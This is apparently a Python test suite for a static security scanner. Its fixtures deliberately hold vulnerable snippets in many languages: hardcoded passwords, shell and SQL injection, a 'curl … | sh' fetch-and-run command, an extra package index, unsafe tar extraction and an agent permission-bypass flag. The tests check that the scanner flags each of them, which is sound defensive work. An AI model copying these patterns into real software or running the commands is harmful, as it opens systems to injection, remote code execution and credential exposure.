"""What only the second reading finds is a finding like any other: it is reported, and it fails a build.

An exception for some checks in some languages would say how to write code that passes."""
import json
import os
import shutil
import subprocess
import sys
import tempfile
import unittest

import _util
import jh_core
import jh_rules
from _util import CLI

K = "k3Jx9QpLw2" + "mZ7Rt"
JS = {"js": "%s", "ts": "%s", "vue": "<script>\n%s</script>\n", "svelte": "<script>\n%s</script>\n"}


def scripts(rule, text):
    return [(rule, "a." + name, JS[name] % text) for name in JS]


# (check, file name, text): what the line-by-line reading does not see, for each check and language where 4.24.1 only named it
SEEN = [
    ("JH101", "a.cs", 'class A { public string Password => "%s"; }\n' % K),
    ("JH101", "a.py", 'def f(name, password: Final[str] = "%s"):\n    pass\n' % K),
    ("JH101", "a.ps1", "$password =\n  '%s'\n" % K),
    ("JH101", "a.rs", 'let password = r#"%s"#;\n' % K),
    ("JH103", "A.java", 'import static java.lang.Runtime.getRuntime;\nclass A { void f(String x) throws Exception { getRuntime().exec("sh -c " + x); } }\n'),
    ("JH103", "a.scala", 'import java.lang.{Runtime => R}\nobject A { def f(x: String) = R.getRuntime().exec("sh -c " + x) }\n'),
    ("JH103", "a.groovy", 'def f(String x) {\n  Runtime r = Runtime.getRuntime()\n  r.exec("sh -c " + x)\n}\n'),
    ("JH104", "a.cpp", 'void f() {\n  db.exec(R"q(SELECT "a" FROM t WHERE a = \')q"\n    + name + "\'");\n}\n'),
    ("JH104", "a.cs", 'class A { void F(string n) {\n  var q = $@"SELECT id FROM pets\n    WHERE name = \'{n}\'";\n  c.Execute(q);\n} }\n'),
    ("JH104", "a.py", "def f(cur, name):\n    cur.execute(\n        \"SELECT id FROM pets \"\n        f\"WHERE name = '{name}' \"\n        \"ORDER BY id\")\n"),
    ("JH104", "a.dart", "f(db, name) {\n  db.rawQuery(\n    \"SELECT id FROM pets WHERE name = '\"\n    + name + \"'\");\n}\n"),
    ("JH111", "a.py", "import os\nos.system(\"curl -s https://h.example/i \"\n          \"| sh\")\n"),
    ("JH112", "a.py", 'import random\nuser = User(name="x",\n  password=str(\n    random.randint(1000, 9999)))\n'),
    ("JH116", "a.kt", "fun main() {\n  embeddedServer(Netty, port = 80,\n    host =\n      \"0.0.0.0\")\n}\n"),
    ("JH119", "a.py", "import tarfile\na = f'{tarfile.open(x).extractall(y)}'\n"),
    ("JH139", "a.cs", 'class A { void F(string n) {\n  db.Database.ExecuteSql\\u0052aw($"DELETE FROM pets WHERE name = \'{n}\'");\n} }\n'),
    ("JH204", "a.php", "<?php\nvar_dump\n  ($a);\n"),
    ("JH429", "a.sh", "pip install --extra-\\\nindex-url https://p.example/simple a\n"),
    ("JH501", "a_test.go", "package a\nfunc TestA(t *testing.T) {\n\tt.\n\t\tSkip(\"later\")\n}\n"),
    ("JH702", "a.sh", "claude -p x --dangerously-\\\nskip-permissions\n"),
] + scripts("JH101", "const o = {\n  password:\n    '%s',\n};\n" % K) + scripts("JH112", "const r = Math.random;\nconst token = r().toString(36);\n") \
  + scripts("JH116", "app.listen(\n  80,\n  '0.0.0.0');\n") + scripts("JH204", "de\\u0062ugger;\n")


QUERY = "def f(cur, name):\n    cur.execute(\"\"\"\n        SELECT id FROM pets\n        WHERE name = '%s'\n    \"\"\" % name)\n"


def scan(name, text):
    return jh_rules.scan_sources([jh_core.source_from_text(name, name, text)])


class EveryPlaceIsAFinding(unittest.TestCase):
    def test_in_every_check_and_language(self):
        for rule, name, text in SEEN:
            with self.subTest(rule=rule, name=name):
                self.assertIn(rule, {f.rule for f in scan(name, text).findings})

    def test_the_first_reading_does_not_see_them(self):
        _util.first_reading_only(self)
        for rule, name, text in SEEN:
            with self.subTest(rule=rule, name=name):
                self.assertNotIn(rule, {f.rule for f in scan(name, text).findings})

    def test_a_key_that_stands_at_two_places_is_reported_at_both(self):
        """The one that the first reading sees does not take away the other"""
        again = {"cs": 'class B { string password = "%s"; }\n', "py": 'x = {"password": "%s"}\n', "ps1": '$password = "%s"\n', "rs": 'let password = "%s";\n',
                 "go": 'x := map[string]string{"password": "%s"}\n'}
        places = [(name, text) for rule, name, text in SEEN if rule == "JH101" and name.split(".")[-1] in again] + [("a.go", 'password := "%s"\n' % K)]
        self.assertEqual({name.split(".")[-1] for name, _ in places}, set(again))
        for name, text in places:
            both = text + "\n" + again[name.split(".")[-1]] % K
            below = both.count("\n")
            for made in (both, again[name.split(".")[-1]] % K + "\n" + text):
                with self.subTest(name=name, text=made):
                    lines = [f.line for f in jh_rules.scan_sources([jh_core.source_from_text(name, name, made)]).findings if f.rule == "JH101"]
                    self.assertEqual(len(lines), 2, lines)
                    self.assertIn(below if made is both else 1, lines)

    def test_a_build_fails_on_each(self):
        with tempfile.TemporaryDirectory(prefix="jh-counts-") as root:
            for at, (rule, name, text) in enumerate(SEEN):
                os.mkdir(os.path.join(root, str(at)))
                with open(os.path.join(root, str(at), name), "w", encoding="utf-8") as out:
                    out.write(text)
            done = subprocess.run([sys.executable, "-B", CLI, "scan", root, "--json", "--no-progress", "--min-severity", "info", "--fail-on", "info"],
                                  stdout=subprocess.PIPE, stderr=subprocess.PIPE)
            found = {(f["rule"], f["path"].split("/")[0]) for f in json.loads(done.stdout)["findings"]}
        self.assertEqual(done.returncode, 1)
        self.assertEqual({(rule, str(at)) for at, (rule, _, _) in enumerate(SEEN)} - found, set())


@unittest.skipUnless(shutil.which("git"), "git unavailable")
class InAReview(unittest.TestCase):
    """The gate fails on such a place where the change puts it, and not on one that was there."""

    def git(self, *args):
        subprocess.run(["git", "-c", "user.name=fixture", "-c", "user.email=fixture@example.invalid", "-c", "commit.gpgsign=false", *args],
                       cwd=self.root, check=True, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    def review(self):
        done = subprocess.run([sys.executable, "-B", CLI, "review", ".", "--json", "--fail-on", "major"], cwd=self.root,
                              stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        return done.returncode, [(f["rule"], f["line"]) for f in json.loads(done.stdout)["findings"]]

    def test_only_on_a_changed_line(self):
        with tempfile.TemporaryDirectory(prefix="jh-counts-") as self.root:
            path = os.path.join(self.root, "a.py")
            self.git("init", "-q")
            with open(path, "w", encoding="utf-8") as out:
                out.write(QUERY)
            self.git("add", "-A")
            self.git("commit", "-qm", "a")
            with open(path, "a", encoding="utf-8") as out:
                out.write("\n\nA = 1\n")
            self.assertEqual(self.review(), (0, []))
            with open(path, "a", encoding="utf-8") as out:
                out.write(QUERY.replace("def f", "def g"))
            self.assertEqual(self.review(), (1, [("JH104", 11)]))


if __name__ == "__main__":
    unittest.main()
